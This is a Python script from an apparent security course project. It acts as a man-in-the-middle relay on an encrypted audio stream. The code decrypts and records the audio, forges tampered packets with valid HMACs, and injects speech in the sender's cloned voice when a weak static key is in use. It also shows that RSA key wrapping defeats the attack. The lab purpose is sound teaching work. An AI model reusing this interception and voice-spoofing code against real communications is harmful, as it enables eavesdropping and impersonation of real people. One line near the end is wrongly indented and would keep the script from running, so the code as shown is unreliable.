"""
mitm.py  --  User C (the MAN-IN-THE-MIDDLE / attacker)
========================================================
Run on Laptop B (the middle laptop).

This program sits between the sender and the receiver. It:
  1. Accepts the incoming connection from the sender (pretending to be
     the receiver from the sender's point of view).
  2. Opens its OWN connection onward to the real receiver.
  3. For every packet that passes through, depending on --attack:
       --attack none     : just forward the bytes untouched (baseline /
                            sanity check, no attack at all)
       --attack passive  : forward UNCHANGED, but if it has the key
                            (weak mode only), also DECRYPT and PLAY the
                            audio locally and save it to a .wav file --
                            i.e. silently eavesdrop without being noticed.
                            --> This is Run 1.
       --attack active   : DECRYPT the chunk (weak mode only), ALTER it
                            (e.g. mute it, reverse it, or mix in noise),
                            RE-ENCRYPT it with the same key, recompute a
                            valid HMAC, and forward the forged packet to
                            the receiver, who has no way to tell it was
                            changed (because the attacker also has the
                            key in weak mode).
                            --> This is Run 2.

In SECURE mode (Run 3), the MITM does NOT have the receiver's RSA private
key, so it can see the wrapped AES key go by but CANNOT unwrap it. It is
physically still "in the middle" and can still forward or corrupt bytes
blindly, but:
  - it cannot decrypt and listen in (defeats passive hacking), and
  - if it corrupts the ciphertext anyway (blind tampering), the
    receiver's HMAC check (computed with the real session key) will FAIL
    and the corrupted chunk will be rejected/flagged instead of silently
    played -- which is itself an important result to show in your report
    (the attack is DETECTED even though the attacker doesn't have the key).

In VOICE_CLONE mode (extra demo, weak mode only, same key requirement as
"active"): instead of muting/adding noise, the receiver hears a message in
the SENDER's own voice. By default this is LIVE -- it reads from a virtual
microphone that is actually the output of a real-time voice-conversion
app (see voice_clone/README.md), so the forged audio
is produced as the attacker speaks, not played back from a file.

Usage:
    python mitm.py --attack none
    python mitm.py --attack passive
    python mitm.py --attack active
    python mitm.py --attack voice_clone --mic-device-index 3
"""
import argparse
import os
import socket
import sys

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "common"))
sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "voice_clone"))
import audio_io  # noqa: E402
import crypto_utils as crypto  # noqa: E402
import config  # noqa: E402

sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))
import network_discovery  # noqa: E402

try:
    from player import ClipPlayer  # noqa: E402
except ImportError:
    ClipPlayer = None  # voice_clone attack simply won't be available


def tamper(raw_pcm: bytes, choice: str = "noise") -> bytes:
    """
    Actively corrupt a chunk of decrypted PCM audio before it is
    re-encrypted and forwarded. Several options are given below -- pick
    whichever makes the most convincing before/after waveform for your
    report; "mute" is the clearest in a waveform screenshot.
    """
    if choice == "mute":
        return b"\x00" * len(raw_pcm)
    if choice == "reverse":
        return raw_pcm[::-1]
    if choice == "noise":
        return os.urandom(len(raw_pcm))
    return raw_pcm


def run(attack: str, listen_port: int, receiver_ip: str, receiver_port: int,
        clip_path: str = "logs/cloned.wav",
        voice_source: str = "live", mic_device_index: int | None = None,
        tamper_mode: str = "noise") -> None:
    listener = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    listener.bind(("0.0.0.0", listen_port))
    listener.listen(1)
    print(f"[MITM] Attack mode = {attack.upper()}")
    print(f"[MITM] Waiting for the sender to connect on port {listen_port} ...")
    
    listener.settimeout(1.0)
    sender_sock = None
    sender_addr = None
    mode_flag = None
    try:
        while True:
            try:
                candidate_sock, candidate_addr = listener.accept()
            except socket.timeout:
                continue
            # A port-scan/discovery probe (e.g. network_discovery.py) connects
            # and disconnects immediately without sending anything. Validate
            # that this connection actually starts the handshake BEFORE we
            # commit to it or open the onward connection to the receiver --
            # otherwise a probe would consume our one-shot accept() and also
            # cause a spurious, failing connection attempt to the receiver.
            try:
                candidate_sock.settimeout(5.0)
                mode_flag = crypto.recv_exact(candidate_sock, 4)
                candidate_sock.settimeout(None)
            except (ConnectionError, socket.timeout) as e:
                print(f"[MITM] Ignoring connection from {candidate_addr} that sent no data "
                      f"(likely a port probe/scan, e.g. network discovery): {e}")
                candidate_sock.close()
                continue
            sender_sock, sender_addr = candidate_sock, candidate_addr
            break
    except KeyboardInterrupt:
        print("\n[MITM] Stopped by user (Ctrl+C).")
        listener.close()
        return

    listener.settimeout(None)
    print(f"[MITM] Sender connected from {sender_addr}")

    print(f"[MITM] Connecting onward to the real receiver {receiver_ip}:{receiver_port} ...")
    receiver_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    receiver_sock.connect((receiver_ip, receiver_port))
    print("[MITM] Connected to receiver. Relaying ...")

    # ---- Relay / inspect the key-exchange handshake ----------------------
    receiver_sock.sendall(mode_flag)

    aes_key = None  # the MITM only learns this in "weak" mode
    if mode_flag == b"WEAK":
        print("[MITM] Sender is using the STATIC shared key -> I already know it:")
        aes_key = config.STATIC_DEMO_KEY
        print(f"[MITM]   key = {aes_key.hex()}")
    elif mode_flag == b"SECR":
        length_bytes = crypto.recv_exact(sender_sock, 4)
        receiver_sock.sendall(length_bytes)
        wrapped_len = int.from_bytes(length_bytes, "big")
        wrapped_key = crypto.recv_exact(sender_sock, wrapped_len)
        receiver_sock.sendall(wrapped_key)
        print(f"[MITM] Captured the RSA-wrapped session key ({wrapped_len} bytes):")
        print(f"[MITM]   {wrapped_key.hex()[:64]}... (truncated)")
        print("[MITM] I do NOT have the receiver's RSA private key, so this is")
        print("[MITM] useless to me -- I cannot recover the real AES session key.")
    else:
        raise ValueError(f"Unknown mode flag from sender: {mode_flag!r}")

    can_decrypt = aes_key is not None
    if attack != "none" and not can_decrypt:
        print("[MITM] NOTE: requested an attack, but I do not have the key in "
              "SECURE mode, so I can only blindly forward or corrupt ciphertext "
              "bytes without understanding them.")

    if attack == "passive" and can_decrypt:
        speaker = audio_io.SpeakerStream()
        writer = audio_io.WaveFileWriter("logs/mitm_eavesdropped_run1.wav")
    else:
        speaker = None
        writer = None

    fake_player = None
    live_mic = None
    if attack == "voice_clone":
        if not can_decrypt:
            raise SystemExit(
                "--attack voice_clone needs the MITM to have the AES key (weak mode), "
                "exactly like --attack active, so it can re-encrypt the spoofed audio "
                "with a valid key/HMAC the receiver will accept."
            )
        if voice_source == "live":
            # LIVE mode (the default): the attacker speaks into a virtual
            # microphone that is actually the OUTPUT of a real-time voice
            # converter (see voice_clone/README.md --
            # e.g. w-okada's real-time voice changer, routed through a
            # virtual audio cable). From this program's point of view it is
            # just another input device -- it reads it exactly like
            # sender.py reads the real microphone, one 0.128s chunk at a
            # time, so the forged audio is generated AS the attacker speaks,
            # not played back from a pre-made file.
            live_mic = audio_io.MicrophoneStream(device_index=mic_device_index)
            print("[MITM] LIVE voice-clone mode: reading from input device "
                  f"{mic_device_index if mic_device_index is not None else '(system default)'}.")
            print("[MITM] This should be the OUTPUT of your real-time voice converter, routed")
            print("[MITM] through a virtual audio cable -- see voice_clone/README.md.")
            print("[MITM] Speak now; every word is forwarded, live, in the sender's cloned voice.")
        else:
            # FILE mode (fallback): loop a single pre-synthesized message.
            # Simpler to set up, but it is the SAME message every time, not
            # a live conversation -- use this only if the real-time
            # converter setup isn't ready yet, and say so in your report.
            if ClipPlayer is None:
                raise SystemExit("voice_clone/player.py could not be imported.")
            if not os.path.exists(clip_path):
                raise SystemExit(
                    f"'{clip_path}' not found. First run, offline:\n"
                    f"  python voice_clone/synthesize.py --reference logs/sender_original_weak.wav "
                    f"--text \"...\" --output {clip_path}"
                )
            fake_player = ClipPlayer(clip_path)
            print(f"[MITM] FILE voice-clone mode (not live): looping '{clip_path}'.")

    packet_count = 0
    try:
        while True:
            body = crypto.recv_packet(sender_sock)
            seq, nonce, tag, ciphertext = crypto.unpack_packet(body)

            if attack == "none":
                # Pure pass-through relay, no attack at all (sanity check).
                receiver_sock.sendall(crypto.pack_packet(seq, nonce, tag, ciphertext))

            elif attack == "passive":
                # Eavesdrop (if possible) but forward byte-for-byte unchanged.
                if can_decrypt:
                    plain = crypto.aes_decrypt(aes_key, nonce, ciphertext)
                    speaker.play_chunk(plain)
                    writer.write_chunk(plain)
                receiver_sock.sendall(crypto.pack_packet(seq, nonce, tag, ciphertext))

            elif attack == "active":
                if can_decrypt:
                    # Full active attack: decrypt, alter, re-encrypt, re-sign.
                    # The incoming seq is REUSED, otherwise the receiver's
                    # replay check would drop the forged packet.
                    plain = crypto.aes_decrypt(aes_key, nonce, ciphertext)
                    forged_plain = tamper(plain, tamper_mode)
                    new_nonce, new_ciphertext = crypto.aes_encrypt(aes_key, forged_plain)
                    new_tag = crypto.packet_tag(aes_key, seq, new_nonce, new_ciphertext)
                    receiver_sock.sendall(crypto.pack_packet(seq, new_nonce, new_tag, new_ciphertext))
                else:
                    # Blind tampering: flip some ciphertext bytes without
                    # understanding them. The receiver's HMAC check (secure
                    # mode uses the REAL session key, which the MITM does
                    # not have) will catch this -- a good result to report.
                    corrupted = bytearray(ciphertext)
                    for i in range(0, len(corrupted), 97):
                        corrupted[i] ^= 0xFF
                    receiver_sock.sendall(crypto.pack_packet(seq, nonce, tag, bytes(corrupted)))
            elif attack == "voice_clone":
                # Same idea as "active", but instead of muting/adding noise,
                # substitute audio in the sender's OWN voice -- either read
                # LIVE from the real-time voice converter (live_mic) or, as
                # a fallback, looped from a pre-synthesized file
                # (fake_player). Still requires the leaked key to
                # re-encrypt/re-sign believably -- exactly like Run 2.
                forged_plain = live_mic.read_chunk() if live_mic else fake_player.next_chunk()
                new_nonce, new_ciphertext = crypto.aes_encrypt(aes_key, forged_plain)
                new_tag = crypto.packet_tag(aes_key, seq, new_nonce, new_ciphertext)
                receiver_sock.sendall(crypto.pack_packet(seq, new_nonce, new_tag, new_ciphertext))
            else:
                raise ValueError("attack must be none / passive / active / voice_clone")

            packet_count += 1
            if packet_count % 50 == 0:
                print(f"[MITM] Relayed {packet_count} packets")
    except (KeyboardInterrupt, ConnectionError) as e:
        print(f"\n[MITM] Stopping ({type(e).__name__}: {e}) ...")
    finally:
        if speaker:
            speaker.close()
        if writer:
            writer.close()
        if fake_player:
            fake_player.close()
        if live_mic:
            live_mic.close()
        sender_sock.close()
        receiver_sock.close()
        print("[MITM] Closed cleanly.")


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="CS401 project - MITM attacker/relay")
    parser.add_argument("--attack", choices=["none", "passive", "active", "voice_clone"], default="none",
                         help="none = Run 0 sanity check, passive = Run 1, active = Run 2, "
                              "voice_clone = extra demo: inject a cloned clip "
                              "(needs logs/cloned.wav from voice_clone/synthesize.py)")
    parser.add_argument("--listen-port", type=int, default=config.PORT_SENDER_TO_MITM)
    parser.add_argument("--receiver-ip", default=config.RECEIVER_IP)
    parser.add_argument("--receiver-port", type=int, default=config.PORT_MITM_TO_RECEIVER)
    parser.add_argument("--clip", default="logs/cloned.wav",
                         help="Path to a pre-synthesized WAV file, used only with "
                              "--voice-source file (fallback, not live)")
    parser.add_argument("--voice-source", choices=["live", "file"], default="live",
                         help="voice_clone attack only. live (default) = capture from a "
                              "real-time voice-converter's virtual-cable output as it is "
                              "spoken (see voice_clone/README.md). file = loop a "
                              "single pre-synthesized clip instead (simpler fallback).")
    parser.add_argument("--mic-device-index", type=int, default=None,
                         help="PyAudio input device index to read from in --voice-source live "
                              "mode (run voice_clone/devices.py to find it). "
                              "Omit to use the system default input device.")
    parser.add_argument("--tamper-mode", choices=["mute", "reverse", "noise"], default="noise",
                         help="--attack active only (weak mode): which audio corruption to "
                              "apply. mute = silence, reverse = reverse each chunk, "
                              "noise = random static (default).")
    parser.add_argument("--auto-discover-receiver", action="store_true",
                         help="Scan the local subnet for the receiver on --receiver-port "
                              "instead of requiring --receiver-ip. Default: off (manual IP).")
    parser.add_argument("--subnet", default=None,
                         help="CIDR subnet to scan when --auto-discover-receiver is used. "
                              "Omit to auto-detect this machine's own /24.")
    args = parser.parse_args()

        receiver_ip = args.receiver_ip
    if args.auto_discover_receiver:
        subnet = args.subnet or network_discovery.get_local_subnet()
        try:
            candidates = network_discovery.scan_subnet(subnet, args.receiver_port)
        except ValueError as e:
            raise SystemExit(f"[MITM] ERROR: invalid subnet '{subnet}': {e}")
        if not candidates:
            raise SystemExit(f"[MITM] ERROR: no receiver found on port "
                              f"{args.receiver_port} in {subnet}. Use --receiver-ip instead.")
        if len(candidates) > 1:
            raise SystemExit(f"[MITM] ERROR: multiple hosts found on port "
                              f"{args.receiver_port}: {', '.join(candidates)}. "
                              f"Re-run with --receiver-ip set explicitly.")
        receiver_ip = candidates[0]
        print(f"[MITM] Auto-discovered receiver at {receiver_ip}:{args.receiver_port}")

    os.makedirs("logs", exist_ok=True)
    run(args.attack, args.listen_port, receiver_ip, args.receiver_port,
        args.clip, args.voice_source, args.mic_device_index, args.tamper_mode)